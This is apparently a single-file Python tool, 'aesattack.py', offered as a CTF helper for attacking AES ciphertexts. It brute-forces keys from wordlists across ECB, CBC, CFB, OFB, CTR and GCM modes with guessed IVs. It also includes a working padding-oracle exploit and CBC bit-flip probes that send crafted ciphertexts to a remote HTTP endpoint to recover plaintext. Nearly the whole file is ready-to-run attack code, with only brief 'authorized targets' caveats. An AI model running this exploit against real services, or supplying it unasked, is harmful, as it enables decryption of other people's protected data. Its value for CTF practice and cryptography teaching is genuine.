#!/usr/bin/env python3
"""
aesattack.py - Combined offline + online AES CTF helper (single-file)

Features:
 - Auto-detect encoding (base64/hex/raw)
 - Offline: brute-force from wordlist or single key; try modes ECB/CBC/CFB/OFB/CTR/GCM; IV guessing
 - Online: padding oracle probing & optional exploit (block-by-block), bit-flip demo against server
 - GCM decrypt if tag supplied
 - Prints results to terminal; optional output file with --out

Usage examples:
  Offline (wordlist file):
    python3 aesattack.py --ciphertext "BASE64_OR_HEX" --ctfmt auto --wordlist /path/rockyou.txt --out results.txt

  Offline (single key):
    python3 aesattack.py --ciphertext "..." --key "YELLOW SUBMARINE"

  Online padding oracle probe:
    python3 aesattack.py --ciphertext "<b64>" --oracle-url "http://target/dec" --oracle-param cipher --oracle-method POST --oracle-valid-indicator "Valid padding"

  Padding oracle exploit (recover plaintext):
    python3 aesattack.py --ciphertext "<b64_including_iv>" --oracle-url "..." --oracle-exploit --oracle-param cipher --oracle-method POST --oracle-valid-indicator "OK" --oracle-delay 0.05

Note:
 - Only use online functions on authorized targets.
 - Padding-oracle exploit can be slow (many HTTP requests).
"""
import argparse
import base64
import binascii
import hashlib
import os
import time
import random
import sys
from collections import namedtuple

# Crypto
from Crypto.Cipher import AES
from Crypto.Util import Counter
from Crypto.Util.Padding import pad, unpad

# HTTP (for online attacks)
try:
    import requests
except Exception:
    requests = None

BLOCK = 16
Result = namedtuple("Result", ["mode", "key_bytes", "iv_bytes", "plaintext_bytes"])

# -------------------------
# Utilities
# -------------------------
def decode_input_autodetect(s: str, fmt: str = "auto"):
    fmt = fmt.lower()
    if fmt == "auto":
        # try base64
        try:
            return base64.b64decode(s), "base64"
        except Exception:
            pass
        # try hex
        try:
            return binascii.unhexlify(s), "hex"
        except Exception:
            pass
        # raw
        return s.encode(), "raw"
    if fmt == "base64":
        return base64.b64decode(s), "base64"
    if fmt == "hex":
        return binascii.unhexlify(s), "hex"
    if fmt == "raw":
        return s.encode(), "raw"
    raise ValueError("Unknown format")

def detect_ecb(ciphertext: bytes):
    blocks = [ciphertext[i:i+BLOCK] for i in range(0, len(ciphertext), BLOCK)]
    return len(blocks) != len(set(blocks))

def printable_score(b: bytes):
    try:
        s = b.decode('utf-8', errors='replace')
    except Exception:
        return 0.0
    good = sum(1 for c in s if 32 <= ord(c) <= 126 or c in '\n\r\t')
    return good / max(1, len(s))

def looks_printable(b: bytes, threshold=0.6):
    return printable_score(b) >= threshold

# -------------------------
# Key variants
# -------------------------
def key_variants_from_passphrase(passphrase: str):
    bs = passphrase.encode(errors='ignore')
    variants = []
    # raw padded/truncated variants
    for size in (16,24,32):
        if len(bs) >= size:
            variants.append(bs[:size])
        else:
            variants.append(bs.ljust(size, b'\x00'))
    # MD5 (16)
    variants.append(hashlib.md5(bs).digest())
    # SHA256 (32), and truncated versions
    sha = hashlib.sha256(bs).digest()
    variants.append(sha)
    variants.append(sha[:16])
    variants.append(sha[:24])
    # if passphrase looks like hex and exact lengths, add raw decode
    if all(c in "0123456789abcdefABCDEF" for c in passphrase) and len(passphrase) in (32,48,64):
        try:
            raw = binascii.unhexlify(passphrase)
            if len(raw) in (16,24,32):
                variants.append(raw)
        except Exception:
            pass
    # dedupe, preserve order
    out = []
    seen = set()
    for v in variants:
        if v not in seen:
            out.append(v)
            seen.add(v)
    return out

# -------------------------
# AES trial decryptors
# -------------------------
def try_decrypt_with_mode(ciphertext: bytes, key_bytes: bytes, mode: str, iv_bytes: bytes=None, gcm_tag: bytes=None):
    try:
        if mode == "ECB":
            cipher = AES.new(key_bytes, AES.MODE_ECB)
            pt = unpad(cipher.decrypt(ciphertext), BLOCK)
            return pt
        elif mode == "CBC":
            if iv_bytes is None: return None
            cipher = AES.new(key_bytes, AES.MODE_CBC, iv_bytes)
            pt = unpad(cipher.decrypt(ciphertext), BLOCK)
            return pt
        elif mode == "CFB":
            if iv_bytes is None: return None
            cipher = AES.new(key_bytes, AES.MODE_CFB, iv_bytes, segment_size=128)
            return cipher.decrypt(ciphertext)
        elif mode == "OFB":
            if iv_bytes is None: return None
            cipher = AES.new(key_bytes, AES.MODE_OFB, iv_bytes)
            return cipher.decrypt(ciphertext)
        elif mode == "CTR":
            if iv_bytes is None: return None
            # try nonce variant (pycryptodome accepts nonce up to 15 bytes)
            try:
                cipher = AES.new(key_bytes, AES.MODE_CTR, nonce=iv_bytes[:15])
                return cipher.decrypt(ciphertext)
            except Exception:
                try:
                    ctr = Counter.new(128, initial_value=int.from_bytes(iv_bytes, 'big'))
                    cipher = AES.new(key_bytes, AES.MODE_CTR, counter=ctr)
                    return cipher.decrypt(ciphertext)
                except Exception:
                    return None
        elif mode == "GCM":
            if iv_bytes is None or gcm_tag is None: return None
            cipher = AES.new(key_bytes, AES.MODE_GCM, nonce=iv_bytes)
            pt = cipher.decrypt_and_verify(ciphertext, gcm_tag)
            return pt
    except Exception:
        return None

def try_all_modes_for_key(ciphertext: bytes, key_bytes: bytes, iv_candidates: list, gcm_tag: bytes=None, modes=None):
    if modes is None:
        modes = ["ECB","CBC","CFB","OFB","CTR","GCM"] if gcm_tag else ["ECB","CBC","CFB","OFB","CTR"]
    found = []
    for mode in modes:
        if mode == "ECB":
            pt = try_decrypt_with_mode(ciphertext, key_bytes, "ECB", None, gcm_tag)
            if pt is not None:
                found.append(Result("ECB", key_bytes, None, pt))
        else:
            for iv in iv_candidates:
                pt = try_decrypt_with_mode(ciphertext, key_bytes, mode, iv, gcm_tag)
                if pt is not None:
                    found.append(Result(mode, key_bytes, iv, pt))
    return found

# -------------------------
# IV candidates builder
# -------------------------
def build_iv_candidates(ciphertext: bytes, iv_input: str=None, key_bytes: bytes=None):
    cand = []
    if iv_input:
        # try hex then raw
        try:
            ivb = binascii.unhexlify(iv_input)
        except Exception:
            ivb = iv_input.encode()
        if len(ivb) == 16:
            cand.append(ivb)
    # zero IV
    cand.append(b'\x00'*16)
    # ciphertext-first-block
    if len(ciphertext) >= 32:
        cand.append(ciphertext[:16])
    # key-as-iv if key provided
    if key_bytes:
        if len(key_bytes) >= 16:
            cand.append(key_bytes[:16])
        else:
            cand.append(key_bytes.ljust(16, b'\x00')[:16])
    # a couple random IVs (small)
    cand.append(os.urandom(16))
    cand.append(os.urandom(16))
    # dedupe preserve order
    out = []
    seen = set()
    for v in cand:
        if v not in seen:
            out.append(v)
            seen.add(v)
    return out

# -------------------------
# Wordlist streaming
# -------------------------
def stream_wordlist(wordlist_arg):
    """Yield candidates. Accept file path or comma-separated inline list."""
    if not wordlist_arg:
        return
    if os.path.isfile(wordlist_arg):
        with open(wordlist_arg, "r", errors="ignore") as fh:
            for ln in fh:
                w = ln.strip()
                if w:
                    yield w
    else:
        for w in (x.strip() for x in wordlist_arg.split(",") if x.strip()):
            yield w

# -------------------------
# Padding oracle probe & exploit (online)
# -------------------------
def probe_padding_oracle_once(oracle_url: str, payload: str, method='POST', param='ciphertext', headers=None, timeout=10):
    if requests is None:
        raise RuntimeError("requests is required for online oracle probing. Install 'requests'.")
    headers = headers or {}
    data = {param: payload}
    try:
        if method.upper() == 'POST':
            r = requests.post(oracle_url, data=data, headers=headers, timeout=timeout)
        else:
            r = requests.get(oracle_url, params=data, headers=headers, timeout=timeout)
    except Exception as e:
        return None, f"HTTP error: {e}"
    return r, r.text[:1000]

def probe_padding_oracle(oracle_url: str, ciphertext_b64: str, method='POST', param='ciphertext', headers=None, expected_valid_indicator=None):
    """Return True/False/None and response info"""
    if requests is None:
        raise RuntimeError("requests required for oracle probing")
    r, info = probe_padding_oracle_once(oracle_url, ciphertext_b64, method, param, headers)
    if r is None:
        return None, info
    text = r.text or ''
    status = r.status_code
    if expected_valid_indicator:
        return (expected_valid_indicator in text), (status, text[:500])
    # Heuristic: 200 -> valid, 4xx/5xx -> invalid (not always correct)
    if 200 <= status < 300:
        return True, (status, text[:500])
    return False, (status, text[:500])

def padding_oracle_attack(ciphertext: bytes, oracle_callable, submit_encode="base64", delay=0.0):
    """Recover plaintext via padding oracle.
       ciphertext must contain IV as first block (len multiple of 16).
       oracle_callable(payload) -> True if padding valid else False.
    """
    if len(ciphertext) % BLOCK != 0:
        raise ValueError("ciphertext length must be multiple of block size and include IV")
    blocks = [ciphertext[i:i+BLOCK] for i in range(0, len(ciphertext), BLOCK)]
    recovered = bytearray()
    total_blocks = len(blocks)
    for block_idx in range(total_blocks-1, 0, -1):
        C_prev = bytearray(blocks[block_idx-1])
        C_curr = bytearray(blocks[block_idx])
        intermediate = [0]*BLOCK
        plain_block = [0]*BLOCK
        for byte_pos in range(BLOCK-1, -1, -1):
            pad_byte = BLOCK - byte_pos
            for i in range(byte_pos+1, BLOCK):
                C_prev[i] = intermediate[i] ^ pad_byte
            found = False
            for guess in range(256):
                orig = C_prev[byte_pos]
                C_prev[byte_pos] = guess
                crafted = bytes(C_prev) + bytes(C_curr)
                if submit_encode == "base64":
                    payload = base64.b64encode(crafted).decode()
                elif submit_encode == "hex":
                    payload = binascii.hexlify(crafted).decode()
                else:
                    payload = crafted
                ok = oracle_callable(payload)
                # small delay to be polite
                if delay:
                    time.sleep(delay)
                if ok:
                    intermediate_val = guess ^ pad_byte
                    intermediate[byte_pos] = intermediate_val
                    plain_block[byte_pos] = intermediate_val ^ blocks[block_idx-1][byte_pos]
                    found = True
                    break
                C_prev[byte_pos] = orig
            if not found:
                raise RuntimeError(f"Failed to recover byte {byte_pos} of block {block_idx}")
        recovered = bytearray(plain_block) + recovered
    # strip padding
    try:
        return unpad(bytes(recovered), BLOCK)
    except Exception:
        return bytes(recovered)

# -------------------------
# Bitflip helper (offline/local or online probe)
# -------------------------
def cbc_bitflip_modify(ciphertext: bytes, block_index: int, byte_index: int, flip_value: int):
    c = bytearray(ciphertext)
    pos = block_index*BLOCK + byte_index
    if pos < 0 or pos >= len(c):
        raise IndexError("position out of range")
    c[pos] ^= (flip_value & 0xff)
    return bytes(c)

# -------------------------
# GCM helper (attempt decrypt if tag supplied)
# -------------------------
def try_gcm_decrypt(ciphertext: bytes, key_bytes: bytes, nonce: bytes, tag: bytes):
    try:
        cipher = AES.new(key_bytes, AES.MODE_GCM, nonce=nonce)
        pt = cipher.decrypt_and_verify(ciphertext, tag)
        return pt
    except Exception:
        return None

# -------------------------
# Main orchestration
# -------------------------
def run_all(args):
    # decode ciphertext
    try:
        ct_raw, fmt_used = decode_input_autodetect(args.ciphertext, args.ctfmt or "auto")
    except Exception as e:
        print(f"[!] Failed to decode ciphertext: {e}")
        return

    print(f"[+] Input length: {len(ct_raw)} bytes (fmt={fmt_used})")
    if detect_ecb(ct_raw):
        print("[+] ECB-like repetition detected (possible ECB).")
    else:
        print("[-] No obvious ECB repetition.")

    # decode gcm tag if provided
    gcm_tag = None
    if args.gcm_tag:
        # try base64 then hex then raw
        try:
            gcm_tag = base64.b64decode(args.gcm_tag)
        except Exception:
            try:
                gcm_tag = binascii.unhexlify(args.gcm_tag)
            except Exception:
                gcm_tag = args.gcm_tag.encode()

    # Prepare IV candidates (if single key provided we'll also later include key-as-iv)
    base_iv_cands = []
    if args.iv:
        try:
            base_iv_cands.append(binascii.unhexlify(args.iv))
        except Exception:
            base_iv_cands.append(args.iv.encode())
    base_iv_cands.append(b'\x00'*16)
    if len(ct_raw) >= 32:
        base_iv_cands.append(ct_raw[:16])
    # add a small set of randoms
    base_iv_cands.append(os.urandom(16))
    base_iv_cands.append(os.urandom(16))
    # dedupe preserve order
    iv_tmp = []
    seen = set()
    for v in base_iv_cands:
        if v and v not in seen:
            iv_tmp.append(v); seen.add(v)
    base_iv_cands = iv_tmp

    found_any = False

    # ---------- OFFLINE: single key variants ----------
    if args.key:
        print(f"[*] Trying variants for provided key/passphrase: {args.key!r}")
        key_vars = key_variants_from_passphrase(args.key)
        print(f"[*] Generated {len(key_vars)} variants; trying modes/IVs...")
        for kb in key_vars:
            ivs = build_iv_candidates(ct_raw, args.iv, kb)
            results = try_all_modes_for_key(ct_raw, kb, ivs, gcm_tag)
            for r in results:
                printable = looks_printable(r.plaintext_bytes)
                print_result(r, printable)
                found_any = True

    # ---------- OFFLINE: wordlist (stream) ----------
    if args.wordlist:
        print(f"[*] Streaming wordlist: {args.wordlist}")
        stream = stream_wordlist(args.wordlist)
        count = 0
        for cand in stream:
            count += 1
            if args.max_candidates and count > args.max_candidates:
                print(f"[!] Reached max candidates {args.max_candidates}")
                break
            # limit per-candidate variants to keep runtime reasonable
            variants = key_variants_from_passphrase(cand)[:6]
            for kb in variants:
                ivs = build_iv_candidates(ct_raw, args.iv, kb)
                results = try_all_modes_for_key(ct_raw, kb, ivs, gcm_tag)
                for r in results:
                    printable = looks_printable(r.plaintext_bytes)
                    print_result(r, printable)
                    found_any = True
            # also try raw padded/truncated candidate directly
            rawk = cand.encode(errors='ignore')
            for size in (16,24,32):
                kb = rawk.ljust(size, b'\x00')[:size]
                ivs = build_iv_candidates(ct_raw, args.iv, kb)
                results = try_all_modes_for_key(ct_raw, kb, ivs, gcm_tag)
                for r in results:
                    printable = looks_printable(r.plaintext_bytes)
                    print_result(r, printable)
                    found_any = True
        print(f"[*] Finished wordlist iteration (processed {count} candidates).")

    # ---------- OFFLINE: small defaults (if no key/wordlist) ----------
    if not args.key and not args.wordlist:
        print("[*] No key or wordlist provided — trying small default set.")
        defaults = ["", "password", "secret", "admin", "12345678", "letmein"]
        for cand in defaults:
            for kb in key_variants_from_passphrase(cand):
                ivs = build_iv_candidates(ct_raw, args.iv, kb)
                results = try_all_modes_for_key(ct_raw, kb, ivs, gcm_tag)
                for r in results:
                    printable = looks_printable(r.plaintext_bytes)
                    print_result(r, printable)
                    found_any = True

    # ---------- ONLINE: padding oracle probe ----------
    if args.oracle_url:
        if requests is None:
            print("[!] requests library not installed; online features disabled. Install 'requests'.")
        else:
            # probe baseline
            print(f"[*] Probing oracle at {args.oracle_url} ...")
            ct_b64 = base64.b64encode(ct_raw).decode()
            ok, info = probe_padding_oracle(args.oracle_url, ct_b64, method=args.oracle_method, param=args.oracle_param, expected_valid_indicator=args.oracle_valid_indicator)
            print(f"[*] Oracle probe: might_be_valid_padding={ok}, info={info}")
            # optional exploit
            if args.oracle_exploit:
                print("[*] Starting padding-oracle exploit (this may be slow and will send many requests).")
                def oracle_callable(payload):
                    # payload is base64 string
                    res, info = probe_padding_oracle(args.oracle_url, payload, method=args.oracle_method, param=args.oracle_param, expected_valid_indicator=args.oracle_valid_indicator)
                    return bool(res)
                try:
                    recovered = padding_oracle_attack(ct_raw, oracle_callable, submit_encode="base64", delay=args.oracle_delay or 0.0)
                    print("[+] Padding oracle exploit recovered plaintext (raw bytes / utf-8 fallback):")
                    try:
                        print(recovered.decode('utf-8'))
                    except Exception:
                        print(repr(recovered))
                    found_any = True
                except Exception as e:
                    print("[!] Padding oracle exploit failed:", e)

    # ---------- ONLINE: bitflip demo (local or remote) ----------
    if args.bitflip:
        # bitflip arg expected as 'block_index:byte_index:hex_xor' or comma list of such
        flips = []
        try:
            for item in args.bitflip.split(','):
                bidx, byteidx, xv = item.split(':')
                flips.append((int(bidx), int(byteidx), int(xv, 16 if xv.startswith('0x') or all(c in '0123456789abcdef' for c in xv.lower()) else 10)))
        except Exception as e:
            print("[!] Invalid --bitflip format. Expected 'block:byte:hex' e.g. 0:0:0x01 or multiple separated by comma")
            flips = []
        if flips:
            print("[*] Performing CBC bitflip demo for flips:", flips)
            if args.key and args.iv:
                # local decrypt after flip
                try:
                    # normalize key
                    key_vars = key_variants_from_passphrase(args.key)
                    kb = key_vars[0]
                    # apply flips one by one to original ciphertext
                    mod = bytearray(ct_raw)
                    for (blk, bpos, x) in flips:
                        pos = blk*BLOCK + bpos
                        if pos >= len(mod):
                            print("[!] flip pos out of range:", pos); continue
                        mod[pos] ^= x & 0xff
                    # try decrypt
                    ivb = None
                    try:
                        ivb = binascii.unhexlify(args.iv)
                    except Exception:
                        ivb = args.iv.encode()
                    pt = try_decrypt_with_mode(bytes(mod), kb, "CBC", ivb)
                    print("[*] After bitflip local decrypt result:")
                    try:
                        print(pt.decode('utf-8'))
                    except Exception:
                        print(repr(pt))
                except Exception as e:
                    print("[!] Bitflip demo error (local):", e)
            if args.oracle_url and requests:
                print("[*] Sending bitflip probes to oracle (server) to see responses:")
                for (blk,bpos,x) in flips:
                    try:
                        mod = bytearray(ct_raw)
                        pos = blk*BLOCK + bpos
                        mod[pos] ^= x & 0xff
                        payload = base64.b64encode(bytes(mod)).decode()
                        ok, info = probe_padding_oracle(args.oracle_url, payload, method=args.oracle_method, param=args.oracle_param, expected_valid_indicator=args.oracle_valid_indicator)
                        print(f"flip {blk}:{bpos}:0x{x:x} -> oracle padding valid? {ok}, info={info}")
                    except Exception as e:
                        print("[!] probe error:", e)

    # ---------- GCM extra test ----------
    if args.gcm_tag and args.key:
        # try decrypt GCM with key variants
        print("[*] Trying GCM decrypt attempts with provided tag and key variants")
        try:
            if args.ctfmt == "hex":
                gcm_tag = binascii.unhexlify(args.gcm_tag)
            else:
                try:
                    gcm_tag = base64.b64decode(args.gcm_tag)
                except Exception:
                    try:
                        gcm_tag = binascii.unhexlify(args.gcm_tag)
                    except Exception:
                        gcm_tag = args.gcm_tag.encode()
        except Exception:
            gcm_tag = args.gcm_tag.encode()
        for kb in key_variants_from_passphrase(args.key):
            ivs = build_iv_candidates(ct_raw, args.iv, kb)
            for iv in ivs:
                pt = try_decrypt_with_mode(ct_raw, kb, "GCM", iv, gcm_tag)
                if pt:
                    print("[+] GCM decrypt success with key variant and IV:")
                    print("Key(hex):", binascii.hexlify(kb).decode())
                    print("IV(hex):", iv.hex() if iv else "None")
                    try:
                        print(pt.decode('utf-8'))
                    except Exception:
                        print(repr(pt))
                    found_any = True

    if not found_any:
        print("[-] No successful / printable decryptions found. Try providing --key or a larger --wordlist, or use online oracle options if available.")
    # optional write to out file
    if args.out:
        print("[*] Also writing run summary to", args.out)
        with open(args.out, "w", encoding="utf-8") as fh:
            fh.write(f"Input length: {len(ct_raw)} bytes (fmt={fmt_used})\n")
            fh.write("Note: full interactive results were printed to terminal.\n")

def print_result(r: Result, printable: bool):
    print("\n=== FOUND ===")
    print("Mode :", r.mode)
    print("Key (hex) :", binascii.hexlify(r.key_bytes).decode())
    print("IV  (hex) :", binascii.hexlify(r.iv_bytes).decode() if r.iv_bytes else "N/A")
    if printable:
        try:
            print("Plaintext:", r.plaintext_bytes.decode('utf-8'))
        except Exception:
            print("Plaintext (repr):", repr(r.plaintext_bytes))
    else:
        print("Plaintext (repr):", repr(r.plaintext_bytes))
    print("=============\n")

# -------------------------
# CLI
# -------------------------
def main():
    p = argparse.ArgumentParser(description="aesattack.py - offline + online AES CTF helper (single file)")
    p.add_argument("--ciphertext", required=True, help="Ciphertext (base64/hex/raw or AUTO)")
    p.add_argument("--ctfmt", default="auto", choices=["auto","base64","hex","raw"], help="ciphertext format")
    p.add_argument("--key", help="Single passphrase/key to try (generates variants)")
    p.add_argument("--wordlist", help="Path to wordlist file OR comma-separated candidates")
    p.add_argument("--iv", help="IV as hex or raw")
    p.add_argument("--gcm-tag", help="GCM tag (base64/hex/raw) if using GCM")
    p.add_argument("--out", help="Optional path to save a brief summary")
    p.add_argument("--max-candidates", type=int, help="Limit number of wordlist candidates to try (for testing)")
    # Online/oracle/bitflip options
    p.add_argument("--oracle-url", help="URL of padding-oracle endpoint (for probing/exploit)")
    p.add_argument("--oracle-param", default="ciphertext", help="Parameter name to send ciphertext (default 'ciphertext')")
    p.add_argument("--oracle-method", default="POST", choices=["POST","GET"], help="HTTP method for oracle")
    p.add_argument("--oracle-valid-indicator", help="Substring in server response indicating valid padding (optional)")
    p.add_argument("--oracle-exploit", action="store_true", help="Attempt padding-oracle exploit (block-by-block) - only on authorised targets")
    p.add_argument("--oracle-delay", type=float, default=0.0, help="Delay (seconds) between oracle requests (politeness/rate-limit)")
    p.add_argument("--bitflip", help="Bitflip spec: 'block:byte:hex' or comma-separated (e.g. 0:0:0x01,1:5:0xff)")
    args = p.parse_args()
    # Run
    run_all(args)

if __name__ == "__main__":
    main()

